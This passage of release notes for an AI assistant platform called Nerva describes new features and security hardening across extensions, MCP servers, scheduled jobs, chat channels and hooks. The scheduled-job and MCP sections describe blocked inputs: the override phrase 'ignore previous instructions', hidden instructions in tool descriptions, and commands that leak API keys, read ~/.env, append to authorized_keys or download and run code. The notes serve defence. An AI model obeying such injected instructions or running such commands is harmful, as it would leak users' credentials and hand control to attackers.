- Memory recall fuses SQLite FTS5 `bm25` lexical ranking into `HybridRetriever` RRF (`H432`/`H447`), `@diff` attaches bounded git working-tree diffs (`H412`), company-mode `/goal` runs enforce owner-pause barriers and deterministic default graders (`H462`), cross-agent `SharedKnowledgeRegistry` enforces `DataSpaces` ACLs (`0.37`), and `nerva` stages verified offline knowledge packs (`0.21`, `#1500`).
- External webhook and email-watcher inputs carry `TaintedStr`/`TaintedValue` quarantine checks at `ToolRPCServer` intake (`TASK-3`), `/metrics` and `/readyz` guard untrusted `Host` headers (`H510`), and command/provider TTS wrappers enforce `voice.persona_voice_consent` on cloned voices (`H525`, `#1499`).

### What changed for you — 2026-11-17

**Extensions: install one somebody else wrote, safely**
- `nerva extensions install ./folder` takes an author's extension (a descriptor, `main.py`
  and its tests), runs its tests and checks in the sealed sandbox that it registers exactly
  what it declares, then puts an install card in front of you. Nothing is installed until you
  accept that card, and nothing becomes callable until you also consent and activate it.
- Python packages can declare an extension; `nerva extensions doctor --installed` checks
  them without ever importing their code, and `nerva extensions install --installed ID`
  submits one the same way.
- `nerva extensions pack export|install` pins a set of extensions by the exact hashes of
  their files and reproduces it elsewhere: one card per extension, never a bulk yes, and a
  pack whose files changed is refused before anything is sent.
- `nerva extensions consent` now shows what you are agreeing to — each capability with its
  risk in one sentence, and what changed since you last agreed — and asks before recording.
- Fixed before release (security review): an extension can no longer be named after a core
  tool or command, and installing one never removes a core tool; a newer install card
  replaces older ones and an outdated card cannot downgrade an extension; cards you never
  answered no longer block later installs; packs also pin each extension's requirements.

**Running Nerva in a container**
- The hub no longer runs as root inside the image. Set `PUID`/`PGID` (or
  `NERVA_UID`/`NERVA_GID`, 1 to 2147483647) and files it writes to a bind mount are yours;
  the container refuses to start if it would still be root.
- `JARVIS_RUNTIME_COORDINATOR=0` switches the background coordinator off; it shows as down
  instead of restarting forever.
- `docker-compose.windows.yml` runs Nerva on Docker Desktop for Windows without host
  networking, reachable only from your own machine and only with a token.

**Nerva in your editor: earlier threads come back**
- An editor can list the Nerva threads it opened, open one again with its earlier messages
  shown (or without them), or continue one in a new thread. A thread stays with the folder it
  was made for, and two editors can never hold the same one.
- Windows editors talking to Nerva inside WSL can use their own paths (`C:\…`); they are
  translated and then kept inside the session folder as before.
- The editor is told how many tokens each answer used, when Nerva measured it.
- `nerva acp --version`.
- Fixed before release (security review): a continued thread is an editor thread for good (it
  can be renewed, closed and given MCP servers, and reloading it keeps its history); the HUD
  cannot continue an editor thread outside its folder; an editor whose thread lapsed and was
  reopened elsewhere can no longer renew or close it; an unreadable thread list is set aside,
  never overwritten; a `\\wsl$` path is used only for the distro Nerva runs in.

**Other agents: a runaway or hostile peer is held back**
- You can suspend an agent peer without deleting its key (HUD, Mesh peers). A peer may send
  60 tasks a minute and at most 5 in one conversation (you can allow up to 20; tasks that name
  no conversation count as one, until you decide them), so two agents cannot ping-pong
  forever. A peer may keep at most 100 tasks waiting, and never pushes another peer's waiting
  tasks out of the inbox.
- A captured task cannot be sent again: each signed request is accepted once, and a peer can
  sign a timestamp and a one-time value so a request older than five minutes is refused.
- Tasks in the A2A inbox are shown with hidden instructions and invisible characters
  neutralised, labelled as coming from a remote agent and closed by a marker the peer cannot
  fake; the raw task is shown only on request. Every task, refusal and decision is a line on
  the audit log, without the task's text.
- Apps using Nerva's OpenAI-compatible API can ask to see tool progress while an answer is
  streamed (`stream_options.include_tool_progress`).

**MCP servers: safer to add, steadier to run**
- A server whose launch command downloads and runs code, writes a login or startup file
  (SSH keys, cron, shell profiles, systemd, launch agents) or injects a library is refused
  when you add or install it, when a saved list is reloaded, and again before it starts.
- A tool whose description or settings hide instructions for the model (or invisible
  characters) is held back from the model and listed as quarantined in the server list
  (`GET /api/admin/mcp`); you can release one exact description by its digest in the
  saved server entry. Very long tool results are
  saved to a private file and the model reads a preview.
- Each server can have its own timeouts, keepalive, idle stop and restart period, a private
  certificate authority or a client certificate (certificate checks are never turned off),
  and can say it handles parallel calls. An idle server stops and comes back on its next
  use; a server and the launcher that started it stop together, and servers left running
  by a crash are cleaned up at the next start.
- Remote (HTTP) servers can now ask for a completion or for your input, under the same
  per-server settings, approval cards and daily budget as local ones; the budget is kept
  across restarts.
- Other apps writing through Nerva's MCP server are rate limited per client, and so are their
  requests to Nerva's agents; a refused call writes nothing and is on the audit log. Refused
  MCP calls tell the model not to retry.
- Fixed before release (security review): the MCP write limit is now really enforced across
  requests; launch commands hidden behind `env`, `timeout`, `uv run`, `npx`, `busybox` and
  similar wrappers are checked too; instructions hidden in a tool's option lists, defaults or
  look-alike letters are caught; a server process that ignores a stop request is killed with
  its launcher; a private client key others can read is refused.

**Configuration from the terminal, with fewer surprises**
- `nerva config set` no longer replaces a whole group of settings with a single value by
  accident: it asks you to add `--force` when you really mean it.
- A mistyped setting name gets a suggestion: "did you mean llm.tool_loop_max_iterations?".
- A change made with `nerva config set`, `unset` or `edit` is now on the audit log, worded
  as a change made from the HUD is (secrets are never written there).
- `nerva config env` lists every environment variable Nerva reads, whether it is set and
  where from (never its value), its default and what it is for. A `.env` line Nerva does not
  read (a typo, or a line from an older version) is flagged, with the name you probably
  meant; `nerva doctor` flags it too.
- `nerva config get NAME --explain` shows where a value comes from: the shipped default,
  your saved setting, an environment variable it names, an administrator's pin or the
  selected posture, with the one in effect marked. It works for environment variables
  (which file or the shell sets it, never its value) and agents (`agents.jarvis.model`).
- Fixed before release: a `nerva config` change and the running hub can no longer write
  settings at the same moment; tokens inside a setting (an MCP server's headers) are hidden
  when a value is shown; `--explain` never shows what an environment variable holds; a
  settings store too old to migrate is left exactly as it is. `nerva config retired` lists
  (hidden) and, with `--purge --yes`, deletes values a migration had to keep aside.
- After an upgrade, `nerva config check` tells you which settings and environment variables
  are new since your previous version. The settings store now records its schema version;
  a future rename or removal of a setting carries your value across, or keeps it aside and
  says so, instead of silently losing it.

### What changed for you — 2026-11-12

**Jobs missed while Nerva was off run once when it comes back**
- If the computer was off or asleep when a scheduled job was due, Nerva now runs the most
  recent missed time once when it starts again, as long as it is still recent: within
  half the job's interval, between 5 minutes and 6 hours (6 hours for a one-time job).
  Older misses are listed in the job's history as "missed while the hub was down" instead
  of all running at once. Paused jobs, the emergency stop and quiet hours still apply,
  and jobs that run every 15 minutes or more often just wait for their next time. At most
  20 jobs are caught up at one start, and a clock that is set wrong (ahead) catches
  nothing up.

**A scheduled job cannot be turned against you or against Nerva itself**
- A job whose prompt hides instructions ("ignore previous instructions"), invisible
  characters, or commands that leak secrets (sending an API key with `curl`, reading
  `~/.env`, appending to `authorized_keys`) is refused when you create or edit it. Prose
  that only mentions these things ("summarize the IAM credentials report") is fine.
- If an existing job is refused when it runs (for example after this update, or because
  it was written straight into the job database), it is paused with the reason and you
  get one notice; it does not count as a failure.
- Text a job pulls in when it runs (its last output, another job's output, a script's
  output, a watched page) is cleaned of invisible characters. If it contains an
  "ignore your instructions" line, the model is told it is quoted data, and the job keeps
  running: a page someone else controls cannot stop your job.
- A job that would stop, restart, update or uninstall Nerva (`systemctl restart
  jarvis-hub`, killing the hub process, `nerva update apply`, `nerva service uninstall`,
  the uninstall script, the restart route), in its prompt or its script, is refused, and so
  is a job whose command Nerva cannot read (a program piped into a shell, a script written
  and then run, a service named by a variable). A scheduled script may not run other script
  files: put everything it needs in the one file. A job's own model turn cannot run such a
  command, type it on the desktop, or rewrite Nerva's `.env` or service files either.
  Restarting other things ("restart the router") is not affected.
- A job can no longer be pointed at another server with your stored model key: an
  endpoint or key written into its settings stops the run, and a pinned provider is
  checked against your signed provider choice every time it fires.

**Job failures say what kind they are, and alert you once per pause**
- Each job incident now carries a type — rate limit, timeout, sign-in, delivery,
  configuration, script, model or unknown — in `nerva jobs incidents` and the incidents API.
- When a job pauses itself after repeated failures you are alerted once; the same failure
  while it stays paused does not alert again. Resuming the job starts afresh, so it can
  alert you again if it fails the same way. If the alert cannot be written, it is retried
  the next time instead of being lost.

**Nerva does not answer itself or the same message twice**
- When WhatsApp, Signal, Matrix, Teams or Google Chat send the same message again (a retry),
  Nerva handles it once, so you never get two approval cards for one message.
- Nerva's own messages coming back are ignored on every one of those channels (on Signal
  and Matrix that used to risk a reply loop). On Matrix you can also list bridge accounts in
  `ignore_users` so a bridge that relays Nerva's replies cannot start a loop.
- WhatsApp status updates, broadcast lists and channel posts are not treated as messages.
- A Telegram command that arrives more than 15 minutes after you sent it (a stuck queue on
  Telegram's side) is not run; Nerva tells you to send it again. Change the limit with
  `JARVIS_CHANNEL_LATE_DELIVERY_S`.
- A message that comes back again much later (after a restart, or a provider's late retry)
  still never gets a second reply card: the card already made for it stands.

**Email is a real conversation channel**
- Nerva reads what your mail server concluded about each sender (SPF, DKIM, DMARC) and
  shows it on the reply card: "verified sender", "sender authentication FAILED" or
  "unverified sender". Name your server in `EMAIL_TRUSTED_AUTHSERV_IDS` (for example
  `mx.google.com`): only its verdict can mark a sender verified; without it every sender
  shows as unverified. A message your server reported as failing is ignored. That alone
  does not stop every forged address (a forgery the server could not judge arrives as
  "unverified"); `EMAIL_REQUIRE_SENDER_AUTH=true` lets in only mail your named server
  verified.
- Auto-replies, bounces, mailing lists and no-reply senders no longer get answered, so a
  vacation responder cannot start a loop.
- Nerva remembers which messages it already handled instead of relying on "unread", and no
  longer marks anything as read in your mailbox. The first time it connects it starts with
  new mail only.
- A mail with only an HTML body is read as text.
- Attachments from a paired sender are read: pictures by your local vision model, text, CSV,
  PDF, Word and Excel files as text. A stranger's attachments are only named.
- Replies stay in the same thread in your mail program (`Re:` subject and thread headers).
- A reply may attach a file with a `MEDIA: /path` line; the approval card names the file,
  the folder it comes from, its size and the start of its fingerprint, and if the file
  changes after you approve it, nothing is sent.
- If the mail server drops the connection in the middle of a check, or one message cannot
  be handled, the other messages are not lost; they are picked up on the next check.
- If your mail server cannot be reached over IPv6, Nerva tries IPv4 once.
**Chat replies: fixes after the security review**
- A reply written in place on Telegram now shows whole words only while it streams, so part
  of a key is never on screen (or in the notification) before the check can recognise it.
- Choice buttons on cards, email subjects, ntfy titles and attachment names are checked
  like the message itself. Invisible characters can no longer hide a key from the check.
- Paths, web addresses and code that mention a key or a password are no longer masked.
- When the agent chooses not to answer, the hub's own notices for that turn (for example
  that your text went to a cloud provider) are still sent.
- `nerva service install` keeps your data folder settings (`JARVIS_HOME` and friends) in the
  service, and only replaces or removes a service file it wrote for this copy of Nerva.
- A quick command can no longer take the name of a built-in alias such as `/h`.

**Run Nerva as your own background service**
- `nerva service install` sets the hub up to start with your session: a systemd user service
  on Linux, a launch agent on macOS. `--dry-run` shows the file first, `--now` also starts it,
  `nerva service show` and `nerva service uninstall` do what they say. It never touches a
  service file it did not write.
- A configuration the hub refuses (an open network address without a token, a bot nobody
  guards, a mistyped setting, a bad profile name) now stops the service for good instead of
  restarting it every few seconds: fix the setting, then start it again. A `.env` problem is
  retried for a minute (or three starts), in case the file was being saved or edited.

**Channels panel and start-up agree**
- The Channels panel refuses a change after which the hub would refuse to start (for example
  a Telegram bot with pairing off and no owner ids), and says why. The email ports follow the
  panel's rule at start too.

**Chat commands**
- Typed from a phone, `/voice —always` works: the dash the keyboard put in is read as `--`.
- Short aliases: `/h`, `/me`, `/estop`, `/unpause`, `/reminder`, `/ctx`.
- In Slack threads and Matrix rooms, `!status` works like `/status` (only for real commands).
- Telegram shows Nerva's commands in its "/" menu: everyone sees the ones they may use, you
  see all of them in your own chat.

**Safer replies on Telegram, Slack, Discord, ntfy, SMS and email**
- Every message Nerva sends on a chat channel is checked last, just before it leaves: an API
  key, a token, a password assignment or any credential the hub holds is masked
  (`[REDACTED:…]`), whatever produced the text — an answer, a command reply, a job, an
  approval card or a reply being written in place. Characters that make a channel reject a
  message are removed.
- A raw provider failure (status code, request id, provider message) no longer reaches the
  chat: you get one sentence saying which provider failed and why (credentials, rate limit,
  server, unknown model).
- An agent or a scheduled job can answer `[SILENT]` to send nothing at all.
- A turn that produced no answer, or failed, now tells you so instead of leaving the chat quiet.

**`nerva chat -i` streams its answers**
- The answer appears line by line while Nerva writes it, with a short line for each tool it
  runs, and you can keep typing at the prompt meanwhile. Questions the turn asks (including a
  missing key, typed without echo) and Ctrl+C to stop the turn work as before.
- `nerva chat -i "first message"` starts the chat with that message; add `--image PATH` or
  `--clipboard-image` to send an image with it.
- When you leave, the chat prints how to come back: `nerva chat -i -r <id>`. If the client
  itself hits an internal error, it says so in one line, prints the same hint and exits
  instead of showing a traceback.

**More in the terminal chat**
- `/copy` puts the last answer on your clipboard (through your terminal, OSC 52; a terminal
  that does not allow it ignores the request). `/where` shows the working directory, its git
  branch and the battery; the chat shows the same line when it starts and warns once when
  the battery runs low while discharging.
- `/queue edit N` takes a queued message back into your draft so you can change it.
- Tab on a command that does not exist offers the closest ones, by name or by what they do
  (`/sesion` finds `/sessions`, `/quota` finds `/usage`).

**Terminal chat fixes after review**
- A git folder that is a pipe, a device or a link, or that belongs to another user, no longer
  stalls or feeds the start-up line: it is skipped. The branch lookup stops at your home folder
  and at another disk.
- Ctrl+C while the chat is still starting now leaves cleanly, with the resume hint.
- The battery is checked once a minute while the chat is open, not only when you press Enter.
- Long answer lines wrap by on-screen width (wide characters count double) and never inside a
  hidden terminal sequence; a few more invisible characters are removed from answers.
- A streamed reply that sends one endless event is stopped with a message instead of filling
  memory.

**A mistyped command gets a suggestion**
- In any chat, an unknown `/command` now answers with the closest commands you may run, for
  example "Did you mean /sessions (the five most recent sessions)?". Nothing is run for you,
  and a guest is only offered commands a guest may use.

**Skill sources, snapshots and diffs from the terminal**
- `nerva skills tap list|add|remove|refresh` manages extra skill sources (GitHub repositories
  pinned to one exact commit). `add` only asks: your approval card decides.
- `nerva skills snapshot export FILE` writes the installed skill set to a private file;
  `nerva skills snapshot import FILE` replays it on another machine, one install at a time
  through the usual owner routes, asks before it starts, and tells you what waits for a card.
- `nerva skills diff NAME` shows what you changed in a Hermes catalog skill or a Nerva
  optional skill, as a diff against its stock copy.
- Fixed before release: `nerva skills diff` and `list-modified` no longer call a skill you
  never touched "edited" after an upgrade (they compare with what was installed and show what
  stock changed separately); `update` no longer restores files you deleted without `--force`;
  `reset` asks first; a snapshot import fails, and says so in its plan, when this machine ships
  another version of an optional skill; `--json` output stays pure JSON when it asks.
- `nerva skills search | inspect | install` find a skill across the catalog and your trusted
  sources, show what it needs, and install it (quarantined, as in the HUD).
- `nerva skills check` lists installed skills whose source moved on; `nerva skills update`
  brings catalog skills up to date (a skill you edited is left alone); `nerva skills
  list-modified` lists the stock skills you changed; `nerva skills reset` puts one back.

**Skill curator status corrected**
- `nerva curator` (status, usage, run, pause, resume, pin, unpin, list-unmanaged, adopt,
  restore, list-archived, archive, prune, backup, rollback, ledger, purge) was already in the
  product; the Hermes status page now counts it as complete. Every change still waits for your
  approval card.

### What changed for you — 2026-11-11

**See what Nerva ran while it answers**
- In the browser chat, each tool a reply uses appears as a small card above the reply
  (running, done, failed), updated as the turn goes. Only the tool's name and state are
  shown, never its inputs or output.
- When a reply asked for something that needs your decision, the reply says so and names
  the cards, with a link to the Decision Inbox.

**The mode rail folds, and becomes a menu on a phone**
- The `»` / `«` button at the top of the rail widens it with labels beside the icons or
  folds it back; the choice is remembered in this browser.
- On a phone-width screen the rail is replaced by a **☰ modes** button that opens the modes
  in a drawer; tap a mode, the dark backdrop or press Escape to close it.
- Pages can put their own buttons beside the page title (Automations has **refresh
  automations**); they disappear when you switch pages.

**Backups: restore, download and upload from the Backup panel**
- Each backup in the Console **Backup** panel has **restore…** and **download**. A restore
  asks first (type RESTORE), then waits as a card in your decision inbox; nothing is restored
  until you accept it there, and the hub applies it at its next start. A staged restore is
  shown in the panel and can be withdrawn.
- **upload a backup…** adds an off-site copy of your backups. It must be encrypted with
  this box's backup key (a plaintext archive is refused: it could carry someone else's
  passwords and approvals). The hub checks it like any restore drill first; one that fails
  is refused and not kept. Its restore card says it was uploaded. Uploads are limited to
  512 MiB; larger archives are restored with `nerva backup restore`.
- A restore now keeps your current credentials and hooks unless you tick **creds** before
  asking for it; the card says which.
- Downloads go straight to disk through your browser.
- A reply's queued cards link straight to that card in the Decision Inbox.
- The panel also lists your file checkpoints (read-only; diff and restore stay on
  `/checkpoints` and `nerva checkpoints`).

**An interactive chat in the terminal: `nerva chat -i`**
- Enter sends. Alt+Enter adds a new line, and so does Shift+Enter on terminals that report
  it separately. A line ending in `\` also continues on the next line. A multi-line paste
  arrives as one message.
- Ctrl+C clears what you are typing. On an empty line while Nerva is working, it stops that
  turn, even after a `/switch`; only a turn your own credential started can be stopped, and
  a step already running may still finish. Messages you queued wait for your next Enter.
  When nothing is running, a second Ctrl+C (or Ctrl+D) leaves.
- Ctrl+X Ctrl+E or `/edit` opens your `$VISUAL`/`$EDITOR` on a private temporary file, and
  the text comes back as your draft. Ctrl+L redraws the screen. Esc Esc discards the draft,
  and Ctrl+Y brings it back.
- Tab completes slash commands you may run and `@file:` paths. Up and Down go through your
  history, which is kept in a private file in your own config folder (never in a hub
  backup); `--no-history` or `NERVA_CHAT_HISTORY=off` keeps none, and a line that states a
  password or PIN is never kept.
- Messages you type while a turn runs wait in a queue (`/queue` to see or drop them).
  `/image PATH` or `/paste-image` sends your next message, with the image, to the vision
  model. `/switch` moves between your sessions. `/model` picks the hub's local model
  (owner only). `/keys` lists every key.
**A room member on another machine**
- A member of one of your rooms can now live on another Nerva hub and use tools on this one, under a permission this hub gives it and can take back. Off until you set `JARVIS_ROOM_PEERS=1` on both hubs.
- Invite from the Console **Remote Members** panel or `nerva rooms invite <room> <member> --tools a,b --url <this hub's address>`. The invitation is a card in your decision inbox; only after you accept it can you take the one-time bundle and hand it to the other hub's owner, who joins with it (`nerva rooms join`, bundle on stdin). Each hub shows a key fingerprint the two owners can compare.
- Everything the member asks for runs here as that member, never as you: your own approval rules and emergency stops apply, a read-only tool answers at once, anything that changes something becomes a card in your inbox. You can pause a room's remote members with the `room:<id>` kill-switch scope.
- Revoke a member and its next call is refused. Change its tools and its permission stops working until you invite it again. Its permission expires after an hour of dispatching (renewed automatically) and for good after a week without renewal.
- Hub-to-hub messages are signed with keys each hub remembers for the other, so a copied permission, a changed message or a replayed one is refused. Keys and permissions are never shown.
**Update Nerva from the HUD or the command line, and undo it**
- First pin what Nerva may update to, once: your SSH or OpenPGP signing keys, or one exact
  commit (`nerva update trust --ssh-key ~/.ssh/id_ed25519.pub`, `--gpg-key key.asc
  --fingerprint …`, or `--pin <commit>`). Changing it is an approval card. Without it Nerva
  refuses every update and says why.
- `nerva update plan` (or "plan" in Console → Restart / Update) shows the commits, files,
  whether the dependency lock changed, files that may migrate, and the version from → to.
- `nerva update apply` queues an approval card. When you accept it, Nerva takes and verifies a
  full backup, moves the checkout forward to the signed commit only, installs the hash-pinned
  lock if it changed, restarts, and checks that it now serves the new version. If that check
  fails it goes back to the previous commit (restoring the backup when a migration may have
  run) and restarts again. A receipt records every step.
- `nerva update rollback` undoes the last update, again behind an approval card;
  `nerva update rollback --offline --yes` works when Nerva cannot start.
- Uncommitted changes in the checkout stop an update, unless you ask for them to be stashed
  (`--stash`); they are never discarded.

**Merge overlapping skills, only when you say so**
- In the Decision Inbox, "find overlaps" shows which of your skills cover the same ground
  (measured on this machine). "draft umbrellas" asks your local model to write one umbrella
  skill per group; each becomes a skill batch with every diff, waiting for your approval.
- Nothing changes until you approve the card. Approving creates the umbrella skill and
  archives the skills it replaces (they can be moved back); rejecting changes nothing.
  Nerva never runs this on its own.
- Only skills your model can already see are merged. The umbrella is recorded as written by
  the model and unsigned; scripts or references of the replaced skills are archived with them,
  not copied, and the card and the umbrella say which.

**Matrix: no plain text into encrypted rooms**
- Before Nerva writes to a Matrix room it checks whether the room is end-to-end encrypted.
  Nerva cannot encrypt Matrix messages yet, so it no longer posts plain text into an
  encrypted room (other members would see "not encrypted"). You can allow it per channel
  (`"encrypted_rooms": "allow_plaintext"`), or run a local encryption proxy such as
  pantalaimon and set `"encrypted_rooms": "proxy"`.
- Encrypted messages Nerva cannot read are counted and logged instead of vanishing.
- Device and cross-signing trust you compared out of band is kept encrypted on disk:
  `python -m agents.core.channels.matrix_e2ee verify …` (see `docs/FLAGS.md`).
- Only a homeserver's "no such state" answer counts as an unencrypted room, and that answer
  is re-checked after 30 seconds; malformed room ids are never sent to.

**Guests never spend your keys**
- A turn from someone other than you (a household token in the HUD, a paired Telegram sender,
  another OpenAI-API key) is refused your credentials at these points: a cloud model route,
  an MCP server you configured, a keyed web-search backend (and its cached results), a skill
  that declares credentials (stored for it or taken from the hub's `.env`), a stored secret
  handle, and the ElevenLabs / Fish Audio voices. Local models and voices still answer them.
  Plugins read their keys from the hub's environment; they are guarded only where a guest's
  turn would reach them (no plugin data for guests, gated tools never offered), not at the
  key itself.
- Your own voice at the hub's microphone (wake word) counts as you for credentials, as before.
- To let guests use one integration, share it in the HUD (Trust card, "credentials shared with
  guests") or with `POST /api/security/credential-shares`. Each share and each stop is written
  to the audit log first (if that fails nothing changes) and recorded with when you made it;
  the ledger is signed with the hub's key, so a copy edited by hand shares nothing.

**Nerva in your code editor (Agent Client Protocol)**
- `nerva acp` makes Nerva the coding agent of Zed, JetBrains IDEs and other ACP editors.
  Each editor thread is a Nerva conversation of its own, working in the folder the editor
  opened (it must be inside your file roots). Answers stream in; tool calls appear as cards;
  Nerva's checklist fills the editor's plan panel; Nerva's slash commands autocomplete.
- When a turn needs your OK, the editor shows the real diff of the file change or the exact
  command. Your answer is the same decision as the approval card in the HUD. If you do not
  answer, cancel, or close the editor, the card is rejected. Nerva never writes files through
  the editor.
- MCP servers your editor passes along are asked about first, run for that thread only,
  are never saved, and are removed when the thread ends.
- Setup for Zed and JetBrains: `docs/ACP_EDITORS.md`; check it with `nerva acp --check`.
  `--token-file` reads your admin token from a private file, so the editor's settings
  hold no token.
- **Security fixes (same day):** the file written after you accept is now always the file
  whose diff you saw (a relative path used to be resolved again later, against your first
  file root; this also affected `/worktree` sessions). The diff is drawn against the file on
  disk, and unsaved editor changes are named. Pages or buffers the editor attaches are
  handed to Nerva as attached content, never as your own words. An editor session the hub
  no longer holds (after a restart, or once `nerva acp` stopped renewing it for five
  minutes) is refused instead of running outside its folder; the editor then opens a new
  one and tells you. Editor MCP servers stop within five minutes of the editor going away.
**The agent sees the type errors its own edit just introduced (language servers)**
- When the agent writes a file that a language server understands (Python, TypeScript/
  JavaScript, Go, Rust, C/C++, shell, YAML, JSON, CSS, HTML, Dockerfile and more), Nerva asks
  the server for its errors before and after the write and hands the agent only the new
  ones — at most 20, each pointing at the line the edit changed — so it can fix them in
  the next step. Errors that were already there are left out. If no server is installed for
  that kind of file, nothing changes. `JARVIS_LSP=0` turns this off.
- Language servers already on your machine (on `PATH`) are found automatically. To add one,
  press **install…** in the HUD's Code Intel panel or run `nerva lsp install pyright`
  (`nerva lsp install-all` for every one Nerva knows how to install): this only puts an
  approval card in front of you, showing the exact package, version and registry. Nothing
  is downloaded until you accept it, and it lands in Nerva's own tools folder.
- A server only starts in a project (a git repository) you have trusted for this, in the
  Code Intel panel or with `nerva lsp trust <folder>`: a language server reads what the
  project ships, and some can be led by it into running the project's own code.
  `nerva lsp untrust <folder>` takes it back and stops its servers.
- Servers are third-party code, so they run in a sandbox that sees only the system, the
  server itself and your project (read-only): no network, and your home folder and Nerva's
  data folder are not there at all. Each server uses its own bundled copy of its runtime
  (TypeScript's own tsserver, a fixed Python), never one the project ships. Where the
  sandbox is unavailable no server starts, unless you set `JARVIS_LSP_REQUIRE_SANDBOX=0`.
  They have memory and CPU limits and are stopped after 10 idle minutes. The Code Intel
  panel and `nerva lsp status` show what is running, the sandbox in force, the trusted
  projects and any server that answers but never reports.
  `nerva lsp list | which | start | stop | restart | clear` manage them; a failed install
  can be cleared and asked for again.
**Your own programs on agent events, each behind an approval card (hooks)**
- Console → **Hooks** (or `nerva hooks add <event> -- /path/to/program …`) runs a program of yours when something happens: before or after a tool call, when a message arrives or a turn ends, when a session starts or ends, after a slash command, when an approval is asked or decided. The event reaches the program as JSON on its stdin, in the same shape Hermes uses, so hook scripts carry over.
- Adding a hook only puts a card in your decision inbox showing the exact command and the fingerprint of every file it runs. Nothing runs until you accept that card. If you edit the script afterwards, the hook stops until you approve it again. Switching a hook off or removing it is immediate.
- A hook on `tool.before` can stop a tool call (exit code 2, or `{"decision": "block"}`). It can never let through a call that would otherwise wait for you or be refused, and it cannot change the call. Mark it a **guard** and a hook that crashes or times out blocks the call too; otherwise the call goes ahead and the failure is logged.
- Hooks run without the hub's keys in their environment, in a private folder, with a timeout. They need an admin token on the hub, and none run in safe mode or while the emergency stop is on. `NERVA_HOOKS=0` switches them all off. Details: `docs/HOOKS.md`.
- **Security fixes (same day):** a hook now runs only while the approval queue still holds your
  acceptance of exactly that hook — a line written into the hooks file by anything else never
  runs, and editing a hook's guard flag, tool matcher or timeout there stops it. The hooks folder
  is closed to the file browser and to the assistant's file writes. With hooks switched off, in
  safe mode or during an emergency stop, a guard no longer blocks every tool call. A hook that
  times out (or is switched off while it runs) is killed together with everything it started.
  Keys in a tool call's arguments are masked before a hook sees them, a hook's block reason
  reaches the model as untrusted text, a damaged hooks file blocks tool calls instead of
  silently dropping your guards, and a hook whose script you edited can be re-approved in one
  step (**re-approve…** in the HUD, `nerva hooks enable <id>`).

**The desktop app starts Nerva, a hotkey from anywhere, notifications and `nerva://` links**
- The desktop app now starts the hub itself when none is running (from your checkout's
  `.venv`, like `start.sh`) and opens the HUD only once the hub says it is ready. Quitting
  the app stops the hub it started, and only that one: a hub you started yourself keeps
  running. If the app crashed, the next launch picks up the hub it left behind instead of
  starting a second one. `NERVA_DESKTOP_HUB=external` makes it only wait for yours.
- **Quick Entry:** press CommandOrControl+Shift+Space anywhere to bring up the floating
  chat with the cursor in it; press it again to hide it. Nothing is sent until you press
  Enter. `NERVA_DESKTOP_QUICK_ENTRY` picks another shortcut or `off`. If another program
  already uses the shortcut, Quick Entry stays off rather than take it.
- **Notifications:** when something new waits for your decision and the HUD is not in
  front, you get a system notification. Clicking it (or "Review in Nerva" on Linux) opens
  the Decision Inbox; you approve or deny there, as always — a notification never decides
  anything. `NERVA_DESKTOP_NOTIFICATIONS=off` silences them.
- **`nerva://` links** open a page of the HUD: `nerva://open/chat`,
  `nerva://open/decision-inbox`, `nerva://open/mcp`, and `nerva://mcp/install?name=…`
  (optionally `&config=…` from a vendor), which opens the MCP install card showing exactly
  what would run. Nothing is installed until you read it, tick the box and press Install.
  Malformed or oversized links do nothing.
- **Which Nerva folder the app may start (security fix, same day):** the app no longer
  looks for a Nerva folder above itself or in the folder it was started from — an
  AppImage runs from the shared temp folder, where another user could leave a fake one.
  Name your folder with `NERVA_DESKTOP_HUB_DIR` or put its path in `hub-dir.txt` in the
  app's settings folder (a development build still finds the checkout it was built in).
  The app starts it only if that folder and every folder above it belong to you or the
  system and nobody else can write to them; otherwise it starts nothing and tells you to
  start the hub yourself. Notifications also drop `<`, `>` and `&` (they could carry
  links on Linux) and are limited to six a minute.

**Skills that need a key ask for it, and skill sources you trust**
- A skill can say which keys or settings it needs (an API key, an account name). Skills Import →
  **Skill setup** lists them, which are set and which are missing. A value you type there is
  stored encrypted on the hub and never shown again, not even its last characters. It goes only
  to that skill's own commands — never into the hub's environment, never into the code
  interpreter (which runs code the model writes), and never to another skill, even one installed
  later under the same name. Removing the skill clears it, and an error message from the skill
  has the value blanked out. A skill that needs a missing value refuses to run and says which one.
- **Skill sources (taps).** Next to the two official Hermes sources (the catalog shipped with
  Nerva, and the pinned network import), you can add a GitHub repository at an exact commit as a
  source, marked trusted or community. Adding one only puts an approval card in your inbox;
  nothing is read from it until you accept. Then you can search every source at once (official
  first) and install from it: each install is fetched at that commit, checked byte for byte,
  approved by the Action Kernel and lands quarantined for your review, as every import does.
  Skills in a source that fail the checks are listed as refused and cannot be installed.
- The panel says which upstream commit each source installs at. The two official ones differ on
  purpose (the network import must be a release); `docs/SKILLS_CATALOG.md` explains it.
**Restart Nerva and see whether it is behind, from the HUD**
- New Console panel **Restart / Update** (Admin group): the version, branch and commit Nerva
  runs, whether its folder has uncommitted changes, and how many commits it is behind its
  upstream, with how long ago that was last checked. "Check now" asks the upstream and shows
  the log while it runs.
- "Restart" asks once, restarts Nerva and waits until it answers again. If Nerva was not
  started by `serve.py` (systemd, `START.bat`, the service do it), the panel says to restart
  it that way instead.
- Updating from the HUD is not offered yet: Nerva has no way to check that new code is code
  you trust (no signed releases or pinned version), so the panel says why and the steps in
  `docs/UPGRADE.md` stay the way to update.

**Channel settings in the HUD**
- New Console panel **Channels** (Admin group): Telegram, Discord, Slack, email, ntfy and SMS,
  each saying whether it is running. Open one to set its token or password, hosts, ports, your
  owner ids or numbers. No more editing `.env` for a channel.
- Tokens and passwords are stored encrypted by Nerva and never shown again, not even their last
  characters. A value set in `.env` wins and is changed there; a value your administrator pinned
  cannot be changed here.
- Channels start with Nerva, so the panel tells you when a change waits for a restart. SMS
  account, numbers and token apply at once.
- A token or password stays with the server it was typed for: change the ntfy server or the
  mail host or port and the token or password is cleared, so you type it again for the new
  server. The ntfy server must use `https://` (plain `http://` only on this machine).
- Email now checks the mail servers' certificates (before, the IMAP and SMTP connections
  accepted any certificate). A mail server on your own network with a self-signed certificate
  keeps working only if you name it (or `email`) in `JARVIS_TLS_INSECURE_TARGETS`.

**Your files in the HUD**
- New Console panel **Files** (Admin group): browse the folders you approve, read a text file,
  download a file, upload new files (pick them or drop them on the list) and make folders. By
  default it shows Nerva's own `workspace`, `outputs` and `reports` folders; list others in
  `JARVIS_FILE_BROWSER_DIRS`. Your home folder, `/`, Nerva's data folder and code, and anything
  holding keys or settings can never be one of them.
- Keys, passwords, tokens, `.env`, SSH and GPG folders, databases and hidden files are never
